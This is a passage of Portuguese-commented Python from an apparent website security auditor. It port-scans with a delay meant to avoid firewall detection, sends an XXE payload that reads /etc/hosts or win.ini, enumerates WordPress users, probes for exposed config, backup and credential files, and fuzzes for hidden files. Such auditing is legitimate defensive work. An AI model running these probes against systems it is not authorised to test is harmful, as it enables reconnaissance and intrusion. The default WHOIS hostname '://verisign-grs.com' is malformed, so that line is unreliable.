    portas_comuns = {
        # --- Transferência de Ficheiros e Acesso Remoto ---
        21: "FTP (Ficheiros)",
        22: "SSH (Acesso Remoto Seguro)",
        23: "Telnet (Inseguro)",
        25: "SMTP (E-mail)",
        53: "DNS (Resolução de Nomes)",
        69: "TFTP",
        
        # --- Infraestrutura Web e Proxies ---
        80: "HTTP (Web Inseguro)",
        110: "POP3 (E-mail)",
        143: "IMAP (E-mail)",
        443: "HTTPS (Web Seguro)",
        465: "SMTPS (E-mail Seguro)",
        993: "IMAPS (E-mail Seguro)",
        995: "POP3S (E-mail Seguro)",
        3128: "Squid Proxy",
        8080: "HTTP-Alt / Tomcat",
        8443: "HTTPS-Alt / Plesk",
        
        # --- Bases de Dados (Críticas se expostas) ---
        1433: "MSSQL (Microsoft SQL)",
        1521: "Oracle DB",
        3306: "MySQL / MariaDB",
        5432: "PostgreSQL",
        6379: "Redis (Cache)",
        27017: "MongoDB (NoSQL)",
        
        # --- Partilha de Ficheiros e Acesso Local ---
        137: "NetBIOS",
        139: "NetBIOS",
        445: "SMB (Partilha Windows)",
        2049: "NFS (Partilha Linux)",
        
        # --- Gestão e Painéis de Controlo ---
        3389: "RDP (Ambiente de Trabalho Remoto Windows)",
        5900: "VNC (Acesso Remoto)",
        10000: "Webmin (Gestão de Servidor)",
        9000: "Portainer / PHP-FPM"
    }
    
    portas_abertas = []
    
    for porta, servico in portas_comuns.items():
        try:
            # Mantemos o timeout em 0.4s para testar as 30 portas rapidamente sem travar a interface
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(0.4)
                resultado = s.connect_ex((hostname, porta))
                if resultado == 0:  
                    portas_abertas.append(f"{porta} ({servico})")
        except:
            continue

        # CORREÇÃO: Pausa obrigatória para a Firewall não detetar rajada de conexões
        time.sleep(0.3)      
    return {
        "portas": portas_abertas if portas_abertas else ["Nenhuma das 30 portas comuns exposta."]
    }

def consultar_registo_whois(url):
    # Extração limpa do domínio (ex: "google.com")
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc or url.split('/')[0]
    
    # Remover espaços em branco residuais
    hostname = hostname.strip().lower()
    
    # Remover a porta se existir (ex: lavbella.localhost:8501 -> lavbella.localhost)
    if ":" in hostname:
        hostname = hostname.split(':')[0]
        
    # Remover o "www." se o utilizador tiver digitado
    if hostname.startswith("www."):
        hostname = hostname[4:]

    # Se for localhost ou IP local, o WHOIS não se aplica
    if "localhost" in hostname or "127.0.0.1" in hostname or hostname == "":
        return {
            "is_local": True,
            "dados": "ℹ️ Ambiente Local: Domínios de desenvolvimento locais (localhost) não possuem registo público de WHOIS."
        }
        
    try:
        # --- CONSULTA REAL VIA SOCKET (Porta 43 - Servidor IANA) ---
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5.0)
        s.connect(("whois.iana.org", 43))
        s.send((hostname + "\r\n").encode("utf-8"))
        
        resposta_iana = b""
        while True:
            dados = s.recv(4096)
            if not dados: break
            resposta_iana += dados
        s.close()
        
        texto_iana = resposta_iana.decode("utf-8", errors="ignore")
        
        # Descobrir qual é o servidor WHOIS específico para a terminação do domínio (ex: .com, .org, .pt)
        servidor_especifico = "://verisign-grs.com" # Padrão para .com/.net
        match_server = re.search(r"refer:\s+(\S+)", texto_iana)
        if match_server:
            servidor_especifico = match_server.group(1).strip()
            
        # Fazer a segunda consulta ao servidor específico do domínio para ter os dados completos
        s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s2.settimeout(5.0)
        s2.connect((servidor_especifico, 43))
        s2.send((hostname + "\r\n").encode("utf-8"))
        
        resposta_final = b""
        while True:
            dados2 = s2.recv(4096)
            if not dados2: break
            resposta_final += dados2
        s2.close()
        
        texto_whois = resposta_final.decode("utf-8", errors="ignore")
        
        # --- PARSER INTELIGENTE (Extração de dados reais via Regex) ---
        # Procurar Entidade Registadora (Registrar)
        reg_by = "Desconhecido"
        m_by = re.search(r"Registrar:\s*(.*)", texto_whois, re.IGNORECASE) or re.search(r"registrar name:\s*(.*)", texto_whois, re.IGNORECASE)
        if m_by: reg_by = m_by.group(1).strip()
        
        # Procurar Dono do Domínio (Registrant)
        reg_to = "GDPR Masked (Protegido por Privacidade)"
        m_to = re.search(r"Registrant Organization:\s*(.*)", texto_whois, re.IGNORECASE)
        if m_to and m_to.group(1).strip() != "": reg_to = m_to.group(1).strip()
        
        # Procurar Datas (Criação, Expiração, Modificação)
        d_creation = "N/A"
        m_creation = re.search(r"Creation Date:\s*(\S+)", texto_whois, re.IGNORECASE) or re.search(r"registered on:\s*(\S+)", texto_whois, re.IGNORECASE)
        if m_creation: d_creation = m_creation.group(1).strip().split("T")[0]
        
        d_expiry = "N/A"
        m_expiry = re.search(r"Registry Expiry Date:\s*(\S+)", texto_whois, re.IGNORECASE) or re.search(r"expiry date:\s*(\S+)", texto_whois, re.IGNORECASE)
        if m_expiry: d_expiry = m_expiry.group(1).strip().split("T")[0]
        
        d_modified = "N/A"
        m_modified = re.search(r"Updated Date:\s*(\S+)", texto_whois, re.IGNORECASE) or re.search(r"last updated:\s*(\S+)", texto_whois, re.IGNORECASE)
        if m_modified: d_modified = m_modified.group(1).strip().split("T")[0]
        
        # Calcular os dias reais que faltam para expirar
        dias_restantes = 365 # Padrão de segurança caso falte a data
        try:
            # Tenta converter a string de expiração (YYYY-MM-DD) para cálculo matemático
            data_exp_dt = datetime.strptime(d_expiry, "%Y-%m-%d")
            dias_restantes = (data_exp_dt - datetime.now()).days
        except:
            pass

        return {
            "is_local": False,
            "registered_to": reg_to,
            "registered_by": reg_by,
            "registered_date": d_creation,
            "expiry_date": d_expiry,
            "expires_in_days": dias_restantes,
            "last_modified": d_modified
        }
        
    except Exception as e:
        return {
            "is_local": True,
            "dados": f"🚨 Falha ao interrogar servidores WHOIS reais: {str(e)}"
        }

def testar_xml_external_entity_xxe(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Payload XXE clássico inofensivo que tenta forçar o servidor a ler o arquivo hosts local
    payload_xxe = """<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [  
      <!ELEMENT foo ANY >
      <!ENTITY xxe SYSTEM "file:///etc/hosts" >]>
    <foo>&xxe;</foo>"""
    
    # Adiciona também uma assinatura de payload para Windows se for o caso
    payload_xxe_win = payload_xxe.replace("file:///etc/hosts", "file:///c:/windows/win.ini")
    
    cabecalhos = {"Content-Type": "application/xml", "User-Agent": "Mozilla/5.0"}
    rotas_api = ["/api", "/xml", "/processar", "/login", "/submeter"]
    vulneravel = False
    
    for rota in rotas_api:
        for payload in [payload_xxe, payload_xxe_win]:
            try:
                # Envia um pedido POST simulando um envio de dados XML
                res = requests.post(base_url + rota, data=payload, headers=cabecalhos, timeout=3, verify=False)
                conteudo = res.text.lower()
                
                # Se o servidor processar o XML e devolver o conteúdo do ficheiro interno, está vulnerável
                if "127.0.0.1" in conteudo or "localhost" in conteudo or "[extensions]" in conteudo:
                    alertas.append(f"🔥 BRECHA CRÍTICA: Vulnerável a XML External Entity (XXE) na rota `{rota}`!")
                    vulneravel = True
                    break
            except:
                continue
        if vulneravel: break
        
    return alertas if alertas else ["✅ Nenhuma vulnerabilidade de processamento XML (XXE) detetada nas rotas comuns."]


def escanear_chaves_api_expostas(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros onde programadores costumam esquecer chaves secretas por engano
    ficheiros_alvo = ["/config.js", "/main.js", "/settings.py", "/app.js", "/env.js"]
    
    # Expressões regulares para detetar chaves da AWS, Google Cloud e Firebase
    padroes_chaves = {
        "Chave de API Google": r"AIza[0-9A-Za-z-_]{35}",
        "Chave Secreta AWS": r"AKIA[0-9A-Z]{16}",
        "Configuração Firebase": r"apiKey:\s*['\"][0-9A-Za-z-_]{35}['\"]"
    }
    
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    for ficheiro in ficheiros_alvo:
        try:
            res = requests.get(base_url + ficheiro, headers=cabecalhos, timeout=3, verify=False)
            if res.status_code == 200:
                texto_codigo = res.text
                for nome_chave, regex in padroes_chaves.items():
                    if re.search(regex, texto_codigo):
                        alertas.append(f"🛑 CRÍTICO: Fuga de Credenciais! Detetada uma `{nome_chave}` exposta dentro de `{ficheiro}`.")
        except:
            continue
            
    return alertas if alertas else ["✅ Nenhuma credencial ou chave secreta de API detetada em ficheiros públicos."]


def analisar_cve_por_versao(url):
    base_url = url.rstrip('/')
    alertas = []
    try:
        res = requests.get(base_url, timeout=3, verify=False)
        servidor = res.headers.get("Server", "").lower()
        
        # Base de dados local simulada de versões antigas conhecidas que contêm CVEs críticas
        versoes_vulneraveis = {
            "apache/2.4.49": "CVE-2021-41773 (Path Traversal Crítico - Permite ler ficheiros do servidor)",
            "apache/2.4.50": "CVE-2021-42013 (RCE - Execução Remota de Comandos)",
            "nginx/1.16": "CVE-2021-23017 (Falha de segurança no processamento DNS)",
            "php/7.4.21": "CVE-2021-21703 (Fuga de Informação na gestão de memória)",
            "php/5.": "Aviso: Esta aplicação está a correr em PHP 5, uma versão obsoleta que já não recebe correções de segurança."
        }
        
        if servidor:
            vulnerabilidade_encontrada = False
            for versao_antiga, descricao_cve in versoes_vulneraveis.items():
                if versao_antiga in servidor:
                    alertas.append(f"🛑 Alerta de CVE Ativo: O cabeçalho expõe `{servidor}`.")
                    alertas.append(f"⚠️ Vulnerabilidade conhecida: {descricao_cve}")
                    vulnerabilidade_encontrada = True
                    break
            if not vulnerabilidade_encontrada:
                alertas.append(f"ℹ️ Servidor detetado: `{servidor}`. Não foram encontradas CVEs críticas mapeadas para esta versão nos nossos registos rápidos.")
        else:
            alertas.append("✅ O servidor omitiu o cabeçalho 'Server'. Boa prática! Dificulta o mapeamento de exploits por atacantes.")
    except Exception as e:
        return [f"🚨 Falha ao analisar assinaturas de versão: {str(e)}"]
        
    return alertas

def escanear_utilizadores_wordpress(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Rota da API nativa do WordPress que expõe os utilizadores reais (User Enumeration)
    rota_api = "/wp-json/wp/v2/users"
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    try:
        resposta = requests.get(base_url + rota_api, headers=cabecalhos, timeout=4, verify=False)
        
        # Se responder 200 e devolver uma lista JSON com dados de utilizadores
        if resposta.status_code == 200 and isinstance(resposta.json(), list) and len(resposta.json()) > 0:
            utilizadores = [user.get("slug") for user in resposta.json() if user.get("slug")]
            if utilizadores:
                alertas.append(f"🛑 FUGA DE INFORMAÇÃO GRAVE: Utilizadores expostos via REST API: `{', '.join(utilizadores)}`.")
                alertas.append("⚠️ Risco: Um atacante já tem os nomes de login verdadeiros. Agora só precisa de fazer um ataque de força bruta à password.")
    except:
        pass
        
    return alertas if alertas else ["✅ Proteção Ativa: A REST API do WordPress está protegida ou não expõe utilizadores."]


def detetar_plugins_vulneraveis_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Lista de plugins muito comuns e que historicamente têm mais CVEs críticas se desatualizados
    plugins_alvo = {
        "elementor": "Elementor Page Builder",
        "woocommerce": "WooCommerce E-Commerce",
        "contact-form-7": "Contact Form 7",
        "wp-file-manager": "WP File Manager (Famoso por falhas de upload de shells)",
        "all-in-one-seo-pack": "All in One SEO"
    }
    
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for plugin, nome_completo in plugins_alvo.items():
        try:
            # O WordPress guarda os ficheiros dos plugins numa rota padrão fixa
            rota_plugin = f"/wp-content/plugins/{plugin}/readme.txt"
            res = requests.head(base_url + rota_plugin, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            
            # Se o ficheiro readme.txt existir (200 OK), o plugin está instalado
            if res.status_code == 200:
                alertas.append(f"ℹ️ Plugin Detetado: `{nome_completo}` está ativo no sistema.")
                alertas.append(f"⚠️ Ação Recomendada: Certifique-se manualmente no painel que o plugin `{plugin}` está na versão mais recente para mitigar CVEs.")
        except:
            continue
            
    return alertas if alertas else ["✅ Varredura Concluída: Nenhum dos plugins comuns da lista de risco foi detetado publicamente."]


def verificar_ficheiros_criticos_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros estruturais do WordPress que nunca devem estar expostos ou acessíveis
    ficheiros_wp = {
        "/wp-config.php": "wp-config.php (Ficheiro de configuração principal. Se estiver exposto, revela a password do banco de dados!)",
        "/wp-config.bak": "Cópia de segurança antiga do wp-config (.bak/.old) deixada por engano no servidor",
        "/wp-links-opml.php": "Ficheiro OPML nativo (Pode revelar versões internas e alimentar ataques de SSRF)",
        "/xmlrpc.php": "xmlrpc.php ativo (Protocolo antigo muito usado por hackers para fazer DDoS amplificado ou força bruta massiva de passwords)"
    }
    
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in ficheiros_wp.items():
        try:
            # Testamos o método POST no xmlrpc e GET nos outros
            if "xmlrpc" in rota:
                res = requests.post(base_url + rota, data="<methodCall><methodName>system.listMethods</methodName></methodCall>", headers=cabecalhos, timeout=3, verify=False)
                if res.status_code == 200 and "methodResponse" in res.text:
                    alertas.append(f"⚠️ Alerta de Infraestrutura: O ficheiro `{descricao}` está ativo. Atacantes usam-no para ataques de força bruta rápidos.")
            else:
                res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
                if res.status_code == 200:
                    alertas.append(f"🛑 BRECHA CRÍTICA: Ficheiro sensível `{descricao}` acessível ao público!")
        except:
            continue
            
    return alertas if alertas else ["✅ Ficheiros de configuração estruturais do WordPress devidamente protegidos e ocultos."]

def verificar_exposicao_login_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Caminhos padrão que devem ser protegidos, alterados ou protegidos por IP
    caminhos_login = ["/wp-login.php", "/wp-admin/"]
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for caminho in caminhos_login:
        try:
            res = requests.get(base_url + caminho, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            # Se responder 200 OK, a página de login está totalmente exposta na rota padrão
            if res.status_code == 200:
                alertas.append(f"⚠️ Alerta de Configuração: O painel de administração `{caminho}` está acessível na rota padrão.")
                alertas.append("💡 Recomendação: Use um plugin de segurança para ocultar o URL de login (ex: mudar de /wp-login.php para um termo secreto).")
                break
        except:
            continue
            
    return alertas if alertas else ["✅ Proteção de Login: O painel padrão não foi exposto ou o acesso está restringido."]


def verificar_debug_logs_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # O ficheiro debug.log guarda erros de PHP e muitas vezes expõe tokens de API e cookies de sessão
    rota_log = "/wp-content/debug.log"
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    try:
        res = requests.get(base_url + rota_log, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
        if res.status_code == 200 and ("stack trace" in res.text.lower() or "wp-content" in res.text.lower()):
            alertas.append("🛑 BRECHA CRÍTICA: O ficheiro `debug.log` do WordPress está exposto publicamente!")
            alertas.append("⚠️ Risco: Este ficheiro contém mensagens de erro internas do PHP que revelam a estrutura do código e dados confidenciais.")
    except:
        pass
        
    return alertas if alertas else ["✅ O ficheiro de logs de depuração (debug.log) está devidamente protegido ou desativado."]


def verificar_indexacao_diretorios_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Rota onde ficam guardados os uploads de ficheiros dos utilizadores no WordPress
    rota_uploads = "/wp-content/uploads/"
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    try:
        res = requests.get(base_url + rota_uploads, headers=cabecalhos, timeout=3, verify=False)
        conteudo = res.text.lower()
        
        # Se o Apache devolver uma listagem de ficheiros (Directory Indexing ativo)
        if res.status_code == 200 and ("index of" in conteudo or "parent directory" in conteudo):
            alertas.append("🛑 VULNERABILIDADE DE INFRAESTRUTURA: A indexação de diretórios está ativa em `/wp-content/uploads/`!")
            alertas.append("⚠️ Risco: Qualquer pessoa ou bot pode navegar pelas pastas do servidor, ver e descarregar todos os ficheiros enviados para o site.")
    except:
        pass
        
    return alertas if alertas else ["✅ Indexação Bloqueada: O Apache impede a listagem pública dos diretórios de uploads do WordPress."]

def verificar_arquivos_instalacao_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros que devem estar inacessíveis após a instalação do WordPress
    ficheiros_instalacao = {
        "/wp-admin/install.php": "install.php (Script de instalação ativo)",
        "/wp-admin/setup-config.php": "setup-config.php (Script de configuração inicial ativo)"
    }
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in ficheiros_instalacao.items():
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            # Se responder 200 OK e contiver termos de instalação, está exposto
            if res.status_code == 200 and ("install" in res.text.lower() or "wordpress" in res.text.lower()):
                alertas.append(f"🛑 FUGA DE INFRAESTRUTURA: O ficheiro `{descricao}` está acessível!")
                alertas.append("⚠️ Risco: Embora o WordPress bloqueie re-instalações se o banco de dados estiver ativo, deixar estes ficheiros expostos consome recursos e revela caminhos internos.")
        except:
            continue
            
    return alertas if alertas else ["✅ Ficheiros de instalação e configuração inicial estão devidamente protegidos ou desativados."]


def escanear_backups_xml_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Nomes comuns que utilizadores/plugins usam para exportar dados do WP
    ficheiros_xml = ["/wordpress.xml", "/backup.xml", "/export.xml", "/data.xml"]
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for ficheiro in ficheiros_xml:
        try:
            res = requests.get(base_url + ficheiro, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            # Verifica se é um ficheiro XML do WordPress legítimo (contém a tag WXR)
            if res.status_code == 200 and "wxr_version" in res.text.lower():
                alertas.append(f"🛑 BRECHA CRÍTICA: Ficheiro de exportação de dados `{ficheiro}` exposto na raiz!")
                alertas.append("⚠️ Risco: Este ficheiro contém uma cópia completa de todos os posts, páginas, categorias e caminhos de uploads do seu site.")
                break
        except:
            continue
            
    return alertas if alertas else ["✅ Nenhum ficheiro residual de exportação XML (.xml) foi encontrado exposto na raiz."]


def mapear_tema_ativo_wp(url):
    base_url = url.rstrip('/')
    alertas = []
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    # Temas padrão do WordPress e alguns muito populares para testar a assinatura no código-fonte
    temas_comuns = ["twentytwentyfour", "twentytwentythree", "twentytwentyos", "astra", "divi", "oceanwp", "hello-elementor"]
    tema_detetado = None
    
    try:
        # 1. Tenta ler a página inicial para procurar caminhos de temas no HTML
        res_home = requests.get(base_url, headers=cabecalhos, timeout=4, verify=False)
        for tema in temas_comuns:
            if f"/wp-content/themes/{tema}/" in res_home.text.lower():
                tema_detetado = tema
                break
                
        # 2. Se detetou, valida se o ficheiro style.css do tema está visível para extrair metadados
        if tema_detetado:
            rota_style = f"/wp-content/themes/{tema_detetado}/style.css"
            res_style = requests.get(base_url + rota_style, headers=cabecalhos, timeout=3, verify=False)
            if res_style.status_code == 200:
                alertas.append(f"ℹ️ Tema Ativo Detetado: `{tema_detetado.upper()}`")
                # Tenta capturar a versão do tema dentro do ficheiro CSS via regex simples
                match_versao = re.search(r"Version:\s*(\S+)", res_style.text, re.IGNORECASE)
                if match_versao:
                    alertas.append(f"ℹ️ Versão do Tema: `{match_versao.group(1).strip()}` (Cruze esta versão com CVEs conhecidas).")
            else:
                alertas.append(f"⚠️ Tema detetado no HTML (`{tema_detetado}`), mas o seu ficheiro `style.css` está inacessível.")
        else:
            alertas.append("✅ Verificação Concluída: O tema ativo utiliza um nome customizado ou não corresponde aos padrões comuns mapeados.")
    except Exception as e:
        return [f"🚨 Falha ao analisar o tema ativo: {str(e)}"]
        
    return alertas

def simular_traceroute(url):
    # Extrair apenas o domínio ou IP limpo
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc or url.split('/')[0]
    if ":" in hostname:
        hostname = hostname.split(':')[0]
        
    if "localhost" in hostname or "127.0.0.1" in hostname or hostname == "":
        return ["ℹ️ Rota Local: Ligações ao localhost não passam pela internet. Salto direto para a máquina local (1 salto)."]

    alertas = []
    try:
        import subprocess
        import platform
        # Detetar o sistema operativo para rodar o comando correto (tracert no Windows, traceroute no Linux)
        comando = ["tracert", "-d", "-h", "5", hostname] if platform.system().lower() == "windows" else ["traceroute", "-m", "5", "-n", hostname]
        
        resultado = subprocess.check_output(comando, stderr=subprocess.STDOUT, text=True, timeout=8)
        linhas = resultado.split("\n")
        
        for linha in linhas:
            if any(char.isdigit() for char in linha) and ("ms" in linha or hostname in linha or "." in linha):
                alertas.append(f"🌐 {linha.strip()}")
    except Exception as e:
        return [f"⚠️ Não foi possível completar o Traceroute. Detalhe: {str(e)}"]
        
    return alertas if alertas else ["✅ Traceroute concluído com sucesso."]


def medir_latencia_dns(url):
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc or url.split('/')[0]
    if ":" in hostname:
        hostname = hostname.split(':')[0]
        
    if "localhost" in hostname or "127.0.0.1" in hostname or hostname == "":
        return ["ℹ️ DNS Local: O domínio local é resolvido instantaneamente pelo ficheiro hosts do sistema operativo (0 ms)."]
        
    try:
        inicio_dns = time.time()
        # Força o sistema a fazer uma resolução de DNS pura na rede
        socket.getaddrinfo(hostname, None)
        tempo_dns = int((time.time() - inicio_dns) * 1000)
        
        if tempo_dns > 150:
            return [f"⚠️ Latência de DNS Alta: O servidor demorou `{tempo_dns} ms` a resolver o nome do domínio.", 
                    "💡 Dica: Considere alterar os NameServers do domínio para um provedor mais rápido (como Cloudflare ou Google)."]
        else:
            return [f"✅ DNS Saudável: Tempo de resolução de nome excelente: `{tempo_dns} ms`."]
    except Exception as e:
        return [f"🚨 Erro de DNS: Falha ao tentar resolver o nome no DNS público: {str(e)}"]


def auditar_compressao_web(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Envia cabeçalhos a dizer ao Apache que o nosso robô aceita receber dados compactados
    cabecalhos = {
        "User-Agent": "Mozilla/5.0",
        "Accept-Encoding": "gzip, deflate, br"
    }
    
    try:
        resposta = requests.get(base_url, headers=cabecalhos, timeout=4, verify=False)
        # Lê o cabeçalho Content-Encoding retornado pelo Apache
        compressao = resposta.headers.get("Content-Encoding", "").lower()
        
        if "gzip" in compressao or "br" in compressao or "deflate" in compressao:
            alertas.append(f"✅ Otimização Ativa: O servidor Apache tem a compressão ligada no servidor (`{compressao}`).")
        else:
            alertas.append("⚠️ Desperdício de Banda: O servidor não compactou a página web (Cabeçalho Content-Encoding ausente).")
            alertas.append("💡 Recomendação: Ative o módulo `mod_deflate` no Apache para reduzir o consumo de dados em até 70%.")
    except Exception as e:
        return [f"🚨 Falha ao analisar compressão de rede: {str(e)}"]
        
    return alertas

def verificar_portas_udp_criticas(url):
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc or url.split('/')[0]
    if ":" in hostname:
        hostname = hostname.split(':')[0]

    # Portas UDP mais importantes em auditorias de segurança
    portas_udp = {
        53: "DNS (Resolução de Nomes)",
        67: "DHCP (Configuração de Rede)",
        123: "NTP (Sincronização de Relógio)",
        161: "SNMP (Gestão de Dispositivos)",
        500: "ISAKMP (VPN IPsec)"
    }
    
    portas_abertas = []
    
    for porta, servico in portas_udp.items():
        try:
            # Sockets UDP usam SOCK_DGRAM
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                s.settimeout(0.5)
                # Envia um pacote vazio (payload) para forçar o serviço a responder ou gerar erro
                s.sendto(b"", (hostname, porta))
                try:
                    s.recvfrom(1024)
                    portas_abertas.append(f"{porta}/UDP ({servico}) - Ativa")
                except socket.timeout:
                    # Em UDP, a falta de resposta (timeout) muitas vezes indica que a porta está aberta/filtrada
                    portas_abertas.append(f"{porta}/UDP ({servico}) - Aberta ou Filtrada (Sem Resposta)")
        except:
            continue
            
    return portas_abertas if portas_abertas else ["✅ Nenhuma porta UDP comum respondeu."]


def auditar_suporte_ipv6(url):
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc or url.split('/')[0]
    if ":" in hostname:
        hostname = hostname.split(':')[0]
        
    if "localhost" in hostname or "127.0.0.1" in hostname:
        return ["ℹ️ IPv6 Local: O localhost suporta o endereço de loopback padrão `::1`."]
        
    alertas = []
    try:
        # Tenta resolver o registo AAAA (IPv6) do domínio de forma nativa
        info = socket.getaddrinfo(hostname, None, socket.AF_INET6)
        ips_ipv6 = list(set([item[4][0] for item in info]))
        alertas.append(f"🌐 **Registos IPv6 (AAAA) Detetados:** {', '.join(ips_ipv6)}")
        alertas.append("✅ Infraestrutura Atualizada: O domínio está pronto para a internet de nova geração.")
    except socket.gaierror:
        alertas.append("⚠️ Falta de Suporte IPv6: O domínio não possui registo AAAA configurado no DNS.")
        alertas.append("💡 Recomendação: Configure um endereço IPv6 para evitar perdas de tráfego vindas de redes puramente IPv6.")
    except Exception as e:
        return [f"🚨 Falha ao validar IPv6: {str(e)}"]
        
    return alertas


def mapear_tabela_arp_linux():
    import platform
    if platform.system().lower() == "windows":
        return ["ℹ️ Módulo restrito: Este mapeamento de vizinhos via tabela ARP usa comandos exclusivos de sistemas Linux."]
        
    alertas = []
    try:
        import subprocess
        # Executa o comando padrão moderno do Linux para ver a cache ARP de vizinhos
        resultado = subprocess.check_output(["ip", "neigh", "show"], stderr=subprocess.STDOUT, text=True, timeout=3)
        linhas = resultado.split("\n")
        
        for linha in linhas:
            linha_limpa = linha.strip()
            if linha_limpa and "lladdr" in linha_limpa:
                # Destaca dispositivos na rede local com o seu IP e Endereço MAC físico
                alertas.append(f"🖥️ {linha_limpa}")
    except Exception as e:
        return [f"⚠️ Não foi possível ler a tabela ARP do Linux: {str(e)}"]
        
    return alertas if alertas else ["✅ Tabela ARP isolada. Nenhum outro dispositivo ativo mapeado na cache local."]

def escanear_diretorios_e_arquivos_ocultos(url):
    base_url = url.rstrip('/')
    parsed_base = urlparse(url)
    
    ficheiros_descobertos = []
    
    # 1. Pastas e nomes de ficheiros comuns que desenvolvedores colocam antes de lançar o site
    diretorios_teste = ["/uploads", "/backup", "/dev", "/v1", "/assets", "/media", "/downloads"]
    nomes_arquivos = ["/backup", "/dados", "/database", "/index", "/main", "/site", "/vulneravel"]
    extensoes = [".zip", ".rar", ".sql", ".pdf", ".bak", ".tar.gz"]
    
    cabecalhos_navegador = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}
    
    # --- PASSO A: Testar se o Apache tem a listagem de diretórios ativa (Indexes) ---
    for pasta in diretorios_teste:
        try:
            res_pasta = requests.get(base_url + pasta, headers=cabecalhos_navegador, timeout=2, verify=False)
            conteudo = res_pasta.text.lower()
            
            # Se o Apache listar os ficheiros abertamente, usamos o BeautifulSoup para capturar todos
            if res_pasta.status_code == 200 and ("index of" in conteudo or "parent directory" in conteudo):
                soup_pasta = BeautifulSoup(res_pasta.text, 'html.parser')
                for tag in soup_pasta.find_all('a', href=True):
                    href = tag['href'].strip()
                    if href.startswith('?') or href.startswith('/') or "parent directory" in tag.text.lower():
                        continue
                    
                    # Montar o caminho completo do ficheiro descoberto na listagem aberta
                    url_completa = f"{base_url}{pasta}/{href}"
                    if not any(item["url"] == url_completa for item in ficheiros_descobertos):
                        ficheiros_descobertos.append({"url": url_completa, "metodo": "Listagem Aberta (Indexes)"})
        except:
            continue

    # --- PASSO B: Força Bruta Inteligente (Fuzzing) para ficheiros soltos na raiz ---
    for nome in nomes_arquivos:
        for ext in extensoes:
            try:
                url_teste = f"{base_url}{nome}{ext}"
                
                # Evita testar se já foi descoberto no passo anterior
                if any(item["url"] == url_teste for item in ficheiros_descobertos):
                    continue
                    
                # Usamos um pedido HEAD ultrarrápido para ver se o ficheiro existe (Código 200)
                res_head = requests.head(url_teste, headers=cabecalhos_navegador, timeout=1.5, verify=False, allow_redirects=False)
                
                if res_head.status_code == 200:
                    ficheiros_descobertos.append({"url": url_teste, "metodo": "Adivinhação (Fuzzing)"})
            except:
                continue

    # --- PASSO C: Medição de Tamanhos de tudo o que foi descoberto ---
    lista_final = []
    for item in ficheiros_descobertos:
        tamanho_texto = "N/A"
        try:
            res_size = requests.head(item["url"], headers=cabecalhos_navegador, timeout=1.5, verify=False)
            tamanho_bytes = res_size.headers.get("Content-Length")
            if tamanho_bytes:
                tamanho_mb = float(tamanho_bytes) / (1024 * 1024)
                tamanho_texto = f"{tamanho_mb:.2f} MB" if tamanho_mb >= 0.1 else f"{(float(tamanho_bytes)/1024):.2f} KB"
        except:
            pass
            
        lista_final.append({
            "url": item["url"],
            "metodo": item["metodo"],
            "tamanho": tamanho_texto
        })

    return lista_final

def verificar_arquivos_diretivas_servidor(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Ficheiros que controlam o comportamento de segurança do Apache, Nginx e IIS
    arquivos_config = {
        "/.htaccess": "Ficheiro .htaccess (Apache) exposto! Pode revelar regras de rewrite e diretivas internas.",
        "/.htpasswd": "Ficheiro .htpasswd (Apache) exposto! Risco crítico: contém credenciais criptografadas de utilizadores do servidor.",
        "/web.config": "Ficheiro web.config (IIS) acessível publicamente.",
        "/nginx.conf": "Ficheiro nginx.conf exposto com regras de proxy do servidor."
    }
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    
    for rota, descricao in arquivos_config.items():
        try:
            res = requests.get(base_url + rota, headers=cabecalhos, timeout=3, verify=False, allow_redirects=False)
            if res.status_code == 200 and any(termo in res.text.lower() for termo in ["rewriteengine", "authuserfile", "configuration"]):
                alertas.append(f"🛑 CRÍTICO: Ficheiro `{descricao}` disponível para leitura pública!")
        except:
            continue
            
    return alertas if alertas else ["✅ Proteção de Diretivas: Ficheiros de configuração de ambiente (.htaccess, web.config) estão inacessíveis."]

def rastrear_dados_engenharia_social(url):
